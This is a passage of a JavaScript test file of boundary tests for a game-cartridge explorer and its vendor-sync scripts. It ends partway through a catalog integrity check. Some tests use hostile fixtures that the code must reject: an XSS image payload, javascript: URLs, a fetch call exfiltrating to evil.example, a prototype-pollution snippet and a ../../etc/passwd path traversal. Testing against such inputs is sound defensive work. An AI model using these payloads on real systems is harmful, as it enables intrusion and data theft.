// Round 5 E2E Tier 2 (Boundary & Corner Cases — BVA):
// UI Surfaces (F10: 6), Vendor Pipeline Setup (F11: 6), 25/25 VM Ecosystem (F12: 5) = 17 tests.
// Strict opaque-box: binds ONLY to public Interface Contracts in PROJECT.md.

import assert from "node:assert/strict";
import { chmodSync, copyFileSync, existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { join, resolve } from "node:path";
import test from "node:test";
import { pathToFileURL } from "node:url";

import {
  ID_EXPLORER_ROOT,
  REPO_ROOT,
  assertRecordedAdapterContract,
  createFakeDom,
  createSystemAdapter,
  createTempDir,
  liveSessionApi,
  loadContractModule,
  loadFixtureBytes,
  loadStoreDiscoveryHelpers,
  readExplorerFile,
  runPython,
  runPythonInline,
  seedDomFromHtmlBody,
  sha256Hex,
  unwrapPbUpsert,
} from "./harness.mjs";

const PB_EXPORTS = [
  "buildPersonalBestKey",
  "createPersonalBestEnvelope",
  "validatePersonalBestEnvelope",
  "upsertPersonalBestRecord",
];

// ===========================================================================
// Feature F10 Boundaries (6 tests)
// ===========================================================================

test("F10.T2.1 — Pool hard-exclusion holds across ALL 4 UI surfaces including percent-encoded & zero-width obfuscated variants (oracle: Pool UI exclusion invariant)", async () => {
  const cabinet = await loadContractModule("super/cabinet.mjs", ["fetchCabinetScores", "isReplayCapable"]);
  const boards = await loadContractModule("super/boards.mjs", ["isPoolGame"]);
  const viewer = await loadContractModule("player/replay-viewer.mjs", ["isPoolExcludedId"]);
  const store = await loadStoreDiscoveryHelpers();
  const variants = ["pool", "super-backroom-pool", "p%6f%6fl", "p\u200bool"];

  for (const variant of variants) {
    assert.equal(cabinet.isReplayCapable({ id: variant, kind: "app", verified: true }), false, `Super must exclude "${variant}"`);
    assert.equal(store.isReplayCapable({ id: variant, kind: "app", verified: true }), false, `Launchpad must exclude "${variant}"`);
    assert.equal(boards.isPoolGame(variant), true, `super/boards.mjs must flag "${variant}" as Pool`);
    assert.equal(viewer.isPoolExcludedId(variant), true, `player/replay-viewer.mjs must flag "${variant}" as Pool`);

    let fetched = false;
    const scores = await cabinet.fetchCabinetScores(
      { id: variant },
      {
        fetchImpl: async () => {
          fetched = true;
          return new Response("{}", { status: 200 });
        },
      },
    );
    assert.equal(fetched, false, `Super fetchCabinetScores must short-circuit without network call for Pool variant "${variant}"`);
    assert.deepEqual(scores.scores, []);
  }
});

test("F10.T2.2 — Self-reported rows NEVER leak via viewerWindow, selfReportedRows, or pagination when opt-in is OFF (oracle: ORIGINAL_REQUEST Option 4 default hidden)", async () => {
  const cabinet = await loadContractModule("super/cabinet.mjs", ["fetchCabinetScores"]);
  const mockFetch = async (url) => {
    if (String(url).includes("/try/league/api")) {
      return new Response(
        JSON.stringify({
          format: "id.leaderboard/v1",
          scope: "bricks",
          rows: [{ player: "LegitPlayer", score: 1200, rank: 1, verificationTier: "verified_roc" }],
          selfReportedRows: [{ player: "LeakAttempt1", score: 999999, rank: 1, verificationTier: "self_reported" }],
          viewerWindow: [{ player: "LeakAttempt2", score: 888888, rank: 1, verificationTier: "self_reported" }],
        }),
        { status: 200, headers: { "content-type": "application/json" } },
      );
    }
    return new Response(JSON.stringify({ items: [] }), { status: 200 });
  };

  const res = await cabinet.fetchCabinetScores({ id: "bricks", offset: 0 }, { fetchImpl: mockFetch });
  const leaked = [...res.scores, ...(res.viewerWindow ?? [])].filter(
    (r) =>
      r.player === "LeakAttempt1" ||
      r.player === "LeakAttempt2" ||
      r.tier === "Self-reported" ||
      r.verificationTier === "self_reported",
  );
  assert.equal(leaked.length, 0, `Self-reported entries leaked into default cabinet view: ${JSON.stringify(leaked)}`);
});

test("F10.T2.3 — Restoring an older save state in /try/system/ save store NEVER wipes Option 4 local PBs (oracle: PROJECT.md F6 + F10 PB isolation)", async () => {
  const saveEnv = await loadContractModule("platforms/save-envelope.mjs", [
    ...PB_EXPORTS,
    "createMemorySaveStore",
    "buildSaveKey",
  ]);
  const adapter = await createSystemAdapter("wasm4");
  try {
    const rom = loadFixtureBytes("wasm4/counter-save.wasm");
    const sha = sha256Hex(rom);
    assert.equal((await adapter.load(rom)).ok, true);
    adapter.runFrame();
    const s1 = adapter.snapshot();
    assert.equal(s1.ok, true);

    const saveStore = saveEnv.createMemorySaveStore({ maxEntries: 32 });
    const sharedKv = new Map();
    const saveKey = saveEnv.buildSaveKey("wasm4", "wasm4-v1", sha);
    const pbKey = saveEnv.buildPersonalBestKey({ systemId: "wasm4", profileId: "wasm4-v1", cartDigestSha256: sha });
    assert.notEqual(saveKey, pbKey);

    const snapEnv = s1.envelope ?? s1;
    assert.equal(saveStore.put(snapEnv).ok, true, "saveStore.put(snapEnv) must store valid id.vm-save/v1 envelope");
    sharedKv.set(saveKey, snapEnv);

    let pb = saveEnv.createPersonalBestEnvelope({
      systemId: "wasm4",
      profileId: "wasm4-v1",
      cartId: "wasm4/counter-save",
      sha256: sha,
      records: [],
    });
    pb = unwrapPbUpsert(
      saveEnv.upsertPersonalBestRecord(pb, { boardId: "main", metric: "score", sort: "desc", value: 42, recordedAt: 5 }),
    );
    assert.equal(saveStore.put(pb).ok, false, "createMemorySaveStore must reject id.vm-pb/v1 envelopes (strict schema isolation)");
    sharedKv.set(pbKey, pb);

    // Advance, then restore S1 from saveStore
    adapter.setInput({ gamepad1: 1 });
    adapter.runFrame();
    const storedSave = saveStore.get("wasm4", "wasm4-v1", sha);
    assert.ok(storedSave, "saveStore.get(sys, prof, sha) must retrieve stored save envelope");
    assert.equal(adapter.restore(storedSave).ok, true);

    const pbAfter = sharedKv.get(pbKey);
    assert.equal(pbAfter?.schema, "id.vm-pb/v1");
    assert.equal(pbAfter?.records?.[0]?.value, 42, "PB must survive save-state restore untouched");
  } finally {
    adapter.dispose?.();
  }
});

test("F10.T2.4 — Corrupted/unknown-system VM replay bundle fails closed in player/replay-viewer.mjs without uncaught crash (oracle: replay viewer fail-closed contract)", async (t) => {
  const replay = await loadContractModule("platforms/vm-replay.mjs", [
    "createRecordedAdapter",
    "encodeVmReplayToRunFrames",
  ]);
  const viewerMod = await loadContractModule("player/replay-viewer.mjs", ["createReplayController"]);

  // Build an authentic modeRoot='system' VM replay bundle for positive control + targeted mutations
  const rom = loadFixtureBytes("wasm4/beacon.wasm");
  const raw = await createSystemAdapter("wasm4");
  const wrapped = replay.createRecordedAdapter(raw, {
    systemId: "wasm4",
    profileId: raw.describe().profileId,
    cartridgeSha256: sha256Hex(rom),
    keyframeInterval: 1,
  });
  let validEnc;
  try {
    assertRecordedAdapterContract(wrapped);
    assert.equal((await wrapped.load(rom)).ok, true);
    wrapped.runFrame();
    wrapped.runFrame();
    validEnc = replay.encodeVmReplayToRunFrames(wrapped.getReplayRecording(), {
      appId: "wasm4-beacon",
      modeRoot: "system",
    });
  } finally {
    wrapped.dispose?.();
  }

  const dom = createFakeDom({ href: "https://id.test/try/player/replays/" });
  try {
    // 1) Positive control: valid modeRoot='system' bundle MUST genuinely verify (prevents vacuous pass on pre-M4 Roc-only code)
    const validCtrl = viewerMod.createReplayController(
      { header: validEnc.header, frames: validEnc.frames },
      { deps: liveSessionApi, romBytes: rom },
    );
    t.after(() => validCtrl?.close?.());
    const validOut = await validCtrl.verify();
    assert.equal(
      validOut?.verified,
      true,
      `Valid modeRoot='system' control bundle must genuinely verify (verified===true) before fail-closed checks, got ${JSON.stringify(validOut)}`,
    );

    // 2) Negative cases: unknown systemId AND corrupted ROM bytes must fail closed cleanly with domain reason
    const unknownEnc = structuredClone(validEnc);
    if (unknownEnc.header?.settings) unknownEnc.header.settings.systemId = "nonexistent-vm-xyz";
    if (unknownEnc.header?.vm) unknownEnc.header.vm.systemId = "nonexistent-vm-xyz";
    for (const f of unknownEnc.frames ?? []) {
      if (f?.payload?.recording) {
        f.payload.recording.systemId = "nonexistent-vm-xyz";
        f.payload.recording.profileId = "nonexistent-vm-xyz";
      }
      if (typeof f?.payload?.systemId === "string") {
        f.payload.systemId = "nonexistent-vm-xyz";
      }
    }

    const negativeCases = [
      {
        label: "unknown-systemId",
        bundle: { header: unknownEnc.header, frames: unknownEnc.frames },
        romBytes: rom,
      },
      {
        label: "corrupted-romBytes",
        bundle: { header: validEnc.header, frames: validEnc.frames },
        romBytes: new Uint8Array([0, 1, 2, 3]),
      },
    ];

    const domainReasonRe = /unknown|unsupported|corrupt|invalid|system|vm|mismatch|digest|hash/i;
    const forbiddenReasonRe = /missing replay dependencies|expected plain json data/i;

    for (const nc of negativeCases) {
      let verOut;
      let thrownErr = null;
      try {
        const ctrl = viewerMod.createReplayController(nc.bundle, {
          deps: liveSessionApi,
          romBytes: nc.romBytes,
        });
        t.after(() => ctrl?.close?.());
        verOut = await ctrl.verify();
      } catch (err) {
        if (err instanceof assert.AssertionError) throw err;
        thrownErr = err;
      }

      if (thrownErr === null) {
        assert.equal(
          verOut?.verified,
          false,
          `${nc.label} must NOT verify as true, got ${JSON.stringify(verOut)}`,
        );
        assert.notEqual(
          verOut?.status,
          "structure_ok",
          `${nc.label} must not fall through to unverified Roc 'structure_ok'`,
        );
        const detail = String(verOut?.error ?? verOut?.reason ?? verOut?.status ?? "");
        assert.doesNotMatch(detail, forbiddenReasonRe, `${nc.label} failed for harness/deps error: ${detail}`);
        assert.match(
          detail,
          domainReasonRe,
          `${nc.label} must report domain fail-closed reason, got: ${JSON.stringify(verOut)}`,
        );
        const handledCleanly =
          verOut?.verified === false ||
          verOut?.ok === false ||
          ["invalid", "unavailable", "unsupported"].includes(verOut?.status);
        assert.equal(handledCleanly, true, `${nc.label} must fail closed cleanly`);
      } else {
        assert.equal(
          thrownErr instanceof TypeError ||
            thrownErr instanceof ReferenceError ||
            thrownErr instanceof RangeError ||
            thrownErr instanceof SyntaxError,
          false,
          `${nc.label} threw unexpected ${thrownErr?.name}: ${thrownErr?.message}`,
        );
        const msg = String(thrownErr?.message ?? "");
        assert.doesNotMatch(msg, forbiddenReasonRe, `${nc.label} threw forbidden deps error: ${msg}`);
        assert.doesNotMatch(msg, /\bstructure_ok\b/i, `${nc.label} threw structure_ok instead of domain error: ${msg}`);
        assert.match(msg, domainReasonRe, `${nc.label} threw non-domain Error: ${msg}`);
      }
    }
  } finally {
    dom.restore();
  }
});

test("F10.T2.5 — Unsafe URLs (javascript:, branch-pinned) & XSS payloads in vendored/leaderboard metadata are neutralized (oracle: UI XSS & URL safety invariants)", async () => {
  const sysMod = await loadContractModule("system/system.mjs", ["mergeAndFilterCartridges"]);
  const safeControl = {
    cartridgeId: "zzt/valid-control",
    id: "zzt/valid-control",
    slug: "valid-control",
    title: "Valid ZZT Control",
    systemId: "zzt",
    spdx: "MIT",
    sha256: "1".repeat(64),
    upstreamUrl: "https://github.com/example/zzt/blob/0123456789abcdef0123456789abcdef01234567/ok.zzt",
    vendorUrl: "https://github.com/developing-today-vendored/zzt/blob/0123456789abcdef0123456789abcdef01234567/ok.zzt",
  };
  const hostileEntry = {
    cartridgeId: "zzt/xss-test",
    id: "zzt/xss-test",
    slug: "xss-test",
    title: "<img src=x onerror=alert(1)>",
    systemId: "zzt",
    spdx: "MIT",
    sha256: "2".repeat(64),
    upstreamUrl: "javascript:alert(1)",
    vendorUrl: "https://github.com/developing-today-vendored/zzt/blob/main/xss.zzt",
  };

  const merged = sysMod.mergeAndFilterCartridges({
    builtIn: [],
    published: [],
    vendored: [safeControl, hostileEntry],
    query: "zzt",
  });

  // Non-vacuity guard: vendored entries MUST actually be processed
  assert.ok(
    Array.isArray(merged) && merged.some((c) => (c.cartridgeId ?? c.id) === "zzt/valid-control"),
    "mergeAndFilterCartridges MUST actually process vendored entries (prevents vacuous pass on empty [])",
  );

  const branchRefRe = /\/(blob|tree)\/(main|master|refs\/heads|refs\/tags)\//i;
  const unsafeSchemeRe = /^(?:javascript|data|vbscript):/i;
  for (const item of merged) {
    for (const urlField of ["upstreamUrl", "vendorUrl"]) {
      const val = String(item[urlField] ?? "");
      assert.equal(
        unsafeSchemeRe.test(val.trim()),
        false,
        `Unsafe ${urlField} scheme MUST NEVER survive into UI cartridge entries: "${val}"`,
      );
      assert.equal(
        branchRefRe.test(val),
        false,
        `Branch/tag-pinned ${urlField} MUST NOT survive into UI cartridge entries: "${val}"`,
      );
    }
  }

  // Real system/system.mjs DOM rendering XSS & href safety verification (never tautological test-local DOM)
  const sysHtml = await readExplorerFile("system/index.html");
  const zztCore = loadFixtureBytes("zzt/core/zzt_core.wasm");
  const zztRom = loadFixtureBytes("zzt/beacon_hall.zzt");
  const vendoredPayload = JSON.stringify({ cartridges: [safeControl, hostileEntry] });
  const dom = createFakeDom({
    href: "https://id.test/try/system/zzt/",
    fetchImpl: async (url) => {
      const s = String(url);
      if (s.includes("zzt_core.wasm")) {
        return new Response(zztCore, { status: 200, headers: { "content-type": "application/wasm" } });
      }
      if (s.includes("beacon_hall.zzt") || s.endsWith(".zzt")) {
        return new Response(zztRom, { status: 200, headers: { "content-type": "application/octet-stream" } });
      }
      if (s.includes("vendored-cartridges.json")) {
        return new Response(vendoredPayload, { status: 200, headers: { "content-type": "application/json" } });
      }
      if (s.includes("/try/store/api")) {
        return new Response(JSON.stringify({ items: [], listings: [] }), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }
      return new Response(JSON.stringify({}), { status: 200, headers: { "content-type": "application/json" } });
    },
  });
  try {
    seedDomFromHtmlBody(dom.document, sysHtml);
    const sysUrl = pathToFileURL(resolve(ID_EXPLORER_ROOT, "system/system.mjs")).href + "?r5_t25_xss=1";
    await import(sysUrl);
    for (let i = 0; i < 40 && dom.document.body.dataset.state !== "ready"; i++) {
      await new Promise((r) => setTimeout(r, 15));
    }
    assert.equal(
      dom.document.body.dataset.state,
      "ready",
      `system/system.mjs must boot to ready state in Fake DOM (got state=${dom.document.body.dataset.state})`,
    );
    const listEl = dom.document.getElementById("cartridge-list");
    assert.ok(listEl, "system/system.mjs must populate #cartridge-list");
    assert.ok(
      listEl.textContent.includes("Valid ZZT Control"),
      `system/system.mjs #cartridge-list must render vendored entry 'Valid ZZT Control', got: ${listEl.textContent.slice(0, 300)}`,
    );
    assert.equal(
      listEl.querySelectorAll("img").length,
      0,
      "Hostile vendored title MUST NEVER inject an <img> element into #cartridge-list",
    );
    assert.equal(
      listEl.innerHTML.includes("<img"),
      false,
      `Hostile vendored title must be HTML-escaped in #cartridge-list innerHTML: ${listEl.innerHTML.slice(0, 300)}`,
    );
    for (const anchor of dom.document.body.querySelectorAll("a")) {
      const href = String(anchor.getAttribute("href") ?? "").trim();
      assert.equal(
        unsafeSchemeRe.test(href),
        false,
        `Unsafe href scheme MUST NEVER render in system.mjs DOM: "${href}"`,
      );
      assert.equal(
        branchRefRe.test(href),
        false,
        `Branch-pinned href MUST NEVER render in system.mjs DOM: "${href}"`,
      );
    }
    dom.document.getElementById("btn-pause")?.click();
    dom.document.getElementById("btn-eject")?.click();
  } finally {
    dom.restore();
  }
});

test("F10.T2.6 — Super boards.mjs supports 5 verification tiers, ASC ranking for racing timeMs, and safe KDA display when deaths=0 (oracle: PROJECT.md F7 + F10 super/boards.mjs)", async () => {
  const boards = await loadContractModule("super/boards.mjs", ["signedStandings", "boards"]);

  // 1) Real async WebCrypto Ed25519-signed super-board/v1 envelope with ASC order & Round 5 tiers
  const kp = await crypto.subtle.generateKey("Ed25519", true, ["sign", "verify"]);
  const now = Date.now();
  const source = {
    key: kp.publicKey,
    game: "rally",
    build: "v1",
    mode: "standard",
    season: "2026-s1",
  };
  const bodyObj = {
    game: "rally",
    build: "v1",
    mode: "standard",
    season: "2026-s1",
    issued: now - 1000,
    expires: now + 60_000,
    direction: "asc",
    sortDirection: "asc",
    metric: "timeMs",
    rows: [
      {
        id: "r-fast",
        name: "Fast",
        score: 38000,
        trust: "verified_replay",
        metrics: { timeMs: 38000, kills: 7, deaths: 0, assists: 1 },
      },
      {
        id: "r-slow",
        name: "Slow",
        score: 45000,
        trust: "verified_ram_watch",
        metrics: { timeMs: 45000, kills: 5, deaths: 0, assists: 2 },
      },
    ],
  };
  const body = JSON.stringify(bodyObj);
  const sigBuf = await crypto.subtle.sign(
    "Ed25519",
    kp.privateKey,
    new TextEncoder().encode("super-board/v1\n" + body),
  );
  const signature = new Uint8Array(sigBuf);

  let res;
  try {
    res = await boards.signedStandings(source, { body, signature }, now);
  } catch (err) {
    assert.fail(
      `super/boards.mjs signedStandings must accept Round 5 tiers & ASC racing order, threw: ${err?.message ?? err}`,
    );
  }
  assert.ok(Array.isArray(res?.rows) && res.rows.length >= 2, `signedStandings must return >=2 rows, got ${JSON.stringify(res)}`);
  assert.equal(res.rows[0].name, "Fast", "ASC signedStandings must place lowest timeMs (38000, Fast) first");
  assert.equal(res.rows[0].place, 1);
  assert.equal(res.rows[1].name, "Slow");
  assert.equal(res.rows[1].place, 2);

  // 2) KDA safety when deaths === 0 via contract-accurate boards.boards(api, game) DOM rendering
  const dom = createFakeDom({ href: "https://id.test/try/super/" });
  const closeCallbacks = [];
  try {
    const localMap = new Map();
    const panelEl = dom.document.createElement("div");
    dom.document.body.appendChild(panelEl);
    const api = {
      panel: () => panelEl,
      local: (k, def) => (localMap.has(k) ? localMap.get(k) : def),
      saveLocal: (k, v) => localMap.set(k, v),
      onClose: (fn) => closeCallbacks.push(fn),
      boardSource: {
        ...source,
        load: async () => ({ body, signature }),
      },
    };
    boards.boards(api, { id: "rally" });
    const officialBtn = panelEl
      .querySelectorAll("button")
      .find((b) => /official|scores/i.test(b.textContent));
    assert.ok(officialBtn, "boards.boards() must render an official scores button inside panelEl");
    officialBtn.click();
    await new Promise((r) => setTimeout(r, 40));
    const text = panelEl.textContent;
    assert.ok(text.includes("Fast"), `Rendered official board must include 'Fast', got: ${text.slice(0, 200)}`);
    assert.equal(text.includes("Infinity"), false, "KDA with deaths=0 must NEVER render 'Infinity'");
    assert.equal(text.includes("NaN"), false, "KDA with deaths=0 must NEVER render 'NaN'");
    const rowKda = res.rows[0]?.kda ?? res.rows[0]?.metrics?.kda;
    const hasFiniteRowKda = typeof rowKda === "number" && Number.isFinite(rowKda) && Math.abs(rowKda - 8) < 1e-6;
    const hasRenderedKda = /(?:kda[^0-9]{0,6}8(?:\.0{1,2})?\b|\b8(?:\.0{1,2})?\s*kda\b|\b7\s*\/\s*0\s*\/\s*1\b)/i.test(text);
    assert.ok(
      hasFiniteRowKda || hasRenderedKda,
      `super/boards.mjs must compute or render finite KDA (expected kda=8 or '7/0/1' for kills=7,deaths=0,assists=1); row=${JSON.stringify(res.rows[0])}, rendered=${text.slice(0, 300)}`,
    );
  } finally {
    for (const fn of closeCallbacks) {
      if (typeof fn === "function") fn();
    }
    dom.restore();
  }
});

// ===========================================================================
// Feature F11 Boundaries (6 tests)
// ===========================================================================

test("F11.T2.1 — vendor_sync.py enforces strict CLI argument contract #3352 with exit code 2 (oracle: AGENTS.md #3352)", () => {
  const badInvocations = [
    ["--bogus-flag"],
    ["--ch"],
    ["--check", "--sync"],
    [],
    ["--check", "--source", ""],
    ["--check", "stray-positional"],
  ];
  for (const args of badInvocations) {
    const res = runPython("pkgs/id/scripts/vendor_sync.py", args);
    assert.equal(
      res.status,
      2,
      `vendor_sync.py ${JSON.stringify(args)} must exit with usage code 2, got ${res.status}\nstderr: ${res.stderr}`,
    );
  }
});

test("F11.T2.2 — vendor_sync.py check_zero_loss rejects single lost cartridge or removed source (oracle: ORIGINAL_REQUEST fail on lost cartridges)", () => {
  const res = runPythonInline(`
import importlib.util
spec = importlib.util.spec_from_file_location("vendor_sync", "pkgs/id/scripts/vendor_sync.py")
vs = importlib.util.module_from_spec(spec)
spec.loader.exec_module(vs)

old_lock = {
    "sources": {
        "src-a": {"cartridges": [{"cartridgeId": "chip8/alpha"}, {"cartridgeId": "chip8/beta"}]},
        "src-b": {"cartridges": [{"cartridgeId": "nes/gamma"}]},
    }
}
# Case 1: single lost cartridge
new_lost_cart = {
    "sources": {
        "src-a": {"cartridges": [{"cartridgeId": "chip8/alpha"}]},
        "src-b": {"cartridges": [{"cartridgeId": "nes/gamma"}]},
    }
}
ok1, err1, _ = vs.check_zero_loss(old_lock, new_lost_cart)
assert (not ok1) and any("REGRESSION_CARTRIDGE_LOST" in str(e) for e in err1), f"Expected REGRESSION_CARTRIDGE_LOST, got ok={ok1}, errs={err1}"

# Case 2: removed source
new_lost_src = {
    "sources": {
        "src-a": {"cartridges": [{"cartridgeId": "chip8/alpha"}, {"cartridgeId": "chip8/beta"}]},
    }
}
ok2, err2, _ = vs.check_zero_loss(old_lock, new_lost_src)
assert (not ok2) and any("REGRESSION_SOURCE_REMOVED" in str(e) for e in err2), f"Expected REGRESSION_SOURCE_REMOVED, got ok={ok2}, errs={err2}"
print("OK")
`);
  assert.equal(res.status, 0, `Zero-loss check test failed:\nstdout: ${res.stdout}\nstderr: ${res.stderr}`);
});

test("F11.T2.3 — cartridge-compiler.mjs PXT-TS rejects network URLs, __proto__, syntax garbage and bounds oversized sprites without eval (oracle: offline sandbox)", async () => {
  const compiler = await loadContractModule("platforms/cartridge-compiler.mjs", [
    "compileCartridgeSource",
    "validateCartridgeArtifact",
  ]);

  const mustRejectSamples = [
    { name: "network-fetch", content: `fetch("https://evil.example/exfil"); info.changeScoreBy(1)` },
    { name: "proto-pollution", content: `const x = {}; x["__proto__"].polluted = true; scene.setBackgroundColor(1)` },
    { name: "syntax-garbage", content: `<<< NOT VALID TYPESCRIPT OR JSON @@@@` },
  ];

  for (const sample of mustRejectSamples) {
    const res = await compiler.compileCartridgeSource({
      systemId: "makecode-arcade",
      files: [{ path: "main.ts", content: sample.content }],
      spdx: "MIT",
    });
    assert.equal(res.ok, false, `Hostile PXT-TS sample (${sample.name}) MUST fail closed`);
  }
  assert.equal(({}).polluted, undefined, "Compiler must never pollute Object.prototype");

  // Oversized 70x70 sprite must either fail closed OR safely clamp to <= 64x64
  const oversizedRes = await compiler.compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [
      {
        path: "main.ts",
        content: `sprites.create(img\`${`${"2 ".repeat(70)}\n`.repeat(70)}\`, SpriteKind.Player)`,
      },
    ],
    spdx: "MIT",
  });
  if (oversizedRes.ok) {
    assert.equal(
      compiler.validateCartridgeArtifact("makecode-arcade", oversizedRes.artifactBytes).ok,
      true,
      "Clamped oversized sprite bundle must pass validateCartridgeArtifact",
    );
    const bundle = JSON.parse(new TextDecoder().decode(oversizedRes.artifactBytes));
    const spriteEntries = Object.values(bundle.sprites ?? {});
    assert.ok(spriteEntries.length >= 1, "Compiled oversized sprite bundle must contain clamped sprite");
    for (const spr of spriteEntries) {
      assert.ok(spr.rows.length <= 64, `Clamped sprite height must be <= 64, got ${spr.rows.length}`);
      for (const row of spr.rows) {
        assert.ok(row.length <= 64, `Clamped sprite row width must be <= 64, got ${row.length}`);
      }
    }
  }
});

test("F11.T2.4 — vendor_sync.py CLI truncated:true guard rejects partial tree EVEN when partial tree has matching cartridges (oracle: PROJECT.md F11 truncation guard)", (t) => {
  const tmp = createTempDir(t, "id-e2e-r5-ghshim-t24-");
  const binDir = join(tmp, "bin");
  mkdirSync(binDir, { recursive: true });
  const ghShimPath = join(binDir, "gh");
  writeFileSync(
    ghShimPath,
    `#!/usr/bin/env python3
import json, os, sys
endpoint = sys.argv[2] if len(sys.argv) > 2 else ""
truncated = os.environ.get("GH_SHIM_TRUNCATED", "1") == "1"
if "git/trees" in endpoint:
    if truncated:
        print(json.dumps({
            "truncated": True,
            "tree": [
                {"path": "game1.ch8", "type": "blob", "sha": "1" * 40},
                {"path": "game2.ch8", "type": "blob", "sha": "2" * 40},
            ],
        }))
    else:
        print(json.dumps({"truncated": False, "tree": []}))
elif "/commits/" in endpoint:
    print(json.dumps({"sha": "c" * 40}))
else:
    print(json.dumps({"default_branch": "main", "license": {"spdx_id": "MIT"}}))
`,
    "utf8",
  );
  chmodSync(ghShimPath, 0o755);

  const sourcesFile = join(tmp, "sources.json");
  const lockFile = join(tmp, "lock.json");
  writeFileSync(
    sourcesFile,
    JSON.stringify({
      schema: "id.vendor-sources/v1",
      vendorOrg: "developing-today-vendored",
      sources: [
        {
          id: "partial-trunc-test",
          kind: "cartridge",
          systemId: "chip8",
          upstreamOwner: "example",
          upstreamRepo: "partial",
          defaultBranch: "main",
          vendorRepo: "partial-trunc-test",
          declaredSpdx: "MIT",
          copyleftFamily: "none",
          licenseFile: "LICENSE",
          licenseEvidence: "MIT LICENSE at root",
          discovery: { mode: "glob", includePatterns: ["*.ch8"] },
        },
      ],
    }),
    "utf8",
  );

  const shimEnvBase = { ...process.env, PATH: `${binDir}:${process.env.PATH ?? ""}` };

  // Positive control proves shim & config are valid
  const ctrlRes = runPython(
    "pkgs/id/scripts/vendor_sync.py",
    ["--sync", "--dry-run", "--sources-file", sourcesFile, "--lock-file", lockFile],
    { env: { ...shimEnvBase, GH_SHIM_TRUNCATED: "0" } },
  );
  assert.equal(ctrlRes.status, 0, `Non-truncated control must exit 0, got ${ctrlRes.status}\nstderr: ${ctrlRes.stderr}`);

  // Partial truncated tree with 2 matching .ch8 blobs MUST STILL fail closed with exit 2 + TREE_TRUNCATED
  const truncRes = runPython(
    "pkgs/id/scripts/vendor_sync.py",
    ["--sync", "--dry-run", "--sources-file", sourcesFile, "--lock-file", lockFile],
    { env: { ...shimEnvBase, GH_SHIM_TRUNCATED: "1" } },
  );
  assert.equal(
    truncRes.status,
    2,
    `Partial truncated tree with matching cartridges MUST fail closed with exit 2, got ${truncRes.status}\nstderr: ${truncRes.stderr}`,
  );
  assert.match(truncRes.stderr, /TREE_TRUNCATED/i, `Expected TREE_TRUNCATED in stderr, got: ${truncRes.stderr}`);
  assert.doesNotMatch(truncRes.stderr, /Traceback|TypeError/, `Must fail cleanly without Traceback/TypeError: ${truncRes.stderr}`);
  assert.equal(existsSync(lockFile), false, "Failed dry-run must not write lockfile");
});

test("F11.T2.5 — vendor_sync.py rejects path traversal in inventoryPath & disambiguates cross-source cartridgeId collisions deterministically (oracle: vendor_sync.py safety)", () => {
  const res = runPythonInline(`
import importlib.util
spec = importlib.util.spec_from_file_location("vendor_sync", "pkgs/id/scripts/vendor_sync.py")
vs = importlib.util.module_from_spec(spec)
spec.loader.exec_module(vs)

# 1) Path traversal in inventoryPath must raise PolicyError
threw = False
try:
    vs.discover_cartridges(
        {
            "id": "evil-inv",
            "kind": "cartridge",
            "upstreamOwner": "example",
            "upstreamRepo": "evil",
            "vendorRepo": "evil",
            "declaredSpdx": "MIT",
            "systemId": "chip8",
            "discovery": {"mode": "manifest-json", "inventoryPath": "../../etc/passwd"},
        },
        [],
        "a" * 40,
        "a" * 40,
        "developing-today-vendored",
        lambda _p: b"",
    )
except vs.PolicyError:
    threw = True
assert threw, "Path traversal ../../etc/passwd in inventoryPath must raise PolicyError"

# 2) Cross-source duplicate cartridgeId disambiguation preserves locked IDs
old_lock = {"sources": {"src-first": {"systemId": "nes", "cartridges": [{"cartridgeId": "nes/demo", "path": "demo.nes"}]}}}
sources_map = {
    "src-first": {"systemId": "nes", "cartridges": [{"cartridgeId": "nes/demo", "path": "demo.nes", "systemId": "nes"}]},
    "src-second": {"systemId": "nes", "cartridges": [{"cartridgeId": "nes/demo", "path": "demo.nes", "systemId": "nes"}]},
}
vs.disambiguate_cross_source_cartridge_ids(sources_map, prev_lock=old_lock)
id1 = sources_map["src-first"]["cartridges"][0]["cartridgeId"]
id2 = sources_map["src-second"]["cartridges"][0]["cartridgeId"]
assert id1 == "nes/demo", f"Previously locked ID must stay stable, got {id1!r}"
assert id2 != id1 and id2.startswith("nes/"), f"Colliding second source must disambiguate cleanly, got {id2!r}"
print("OK")
`);
  assert.equal(res.status, 0, `Path traversal & collision disambiguation failed:\nstdout: ${res.stdout}\nstderr: ${res.stderr}`);
});

test("F11.T2.6 — catalog.py enforces strict CLI contract #3352 and detects stale/tampered artifacts via public index validator/builder (oracle: catalog.py #3352 & integrity)", () => {
  const badFlag = runPython("pkgs/id-explorer/catalog.py", ["--unknown-flag"]);
  assert.equal(badFlag.status, 2, `catalog.py --unknown-flag must exit 2, got ${badFlag.status}`);

  const badUrl = runPython("pkgs/id-explorer/catalog.py", ["--provenance-json", "--dt-repo-url", "javascript:alert(1)"]);
  assert.equal(badUrl.status, 2, `catalog.py must reject non-https --dt-repo-url with exit 2, got ${badUrl.status}`);

  const conflictingFlags = runPython("pkgs/id-explorer/catalog.py", ["--write", "--write-vendored-cartridges"]);
  assert.equal(conflictingFlags.status, 2, `catalog.py conflicting mode flags must exit 2, got ${conflictingFlags.status}`);

  const pyRes = runPythonInline(`
import copy, importlib.util, json
from pathlib import Path

spec = importlib.util.spec_from_file_location("explorer_catalog", "pkgs/id-explorer/catalog.py")
cat = importlib.util.module_from_spec(spec)
spec.loader.exec_module(cat)

repo = Path(".").resolve()
index_path = repo / "pkgs/id-explorer/src/vendored-cartridges.json"
assert index_path.exists(), f"Missing {index_path}"
doc = json.loads(index_path.read_text(encoding="utf-8"))

# 1) Live artifact validates and matches fresh build
cat.validate_vendored_cartridges_index(doc)
built = cat.build_vendored_cartridges_index(repo)
assert doc == built, "Live src/vendored-cartridges.json is out of sync with build_vendored_cartridges_index()"

# 2) Stale artifact (valid schema with 1 dropped cartridge) is detected as stale (!= built)
stale = copy.deepcopy(doc)
dropped = stale["cartridges"].pop()
stale["totalCartridges"] -= 1
sys_id = dropped["systemId"]
stale["countsBySystem"][sys_id] -= 1
if stale["countsBySystem"][sys_id] == 0:
    del stale["countsBySystem"][sys_id]
cat.validate_vendored_cartridges_index(stale)
assert stale != built, "Stale artifact with dropped cartridge must differ from built index"

# 3) Tampered artifacts MUST raise ValueError in validate_vendored_cartridges_index()
def expect_invalid(mutated, label):
    try:
        cat.validate_vendored_cartridges_index(mutated)
    except ValueError:
        return
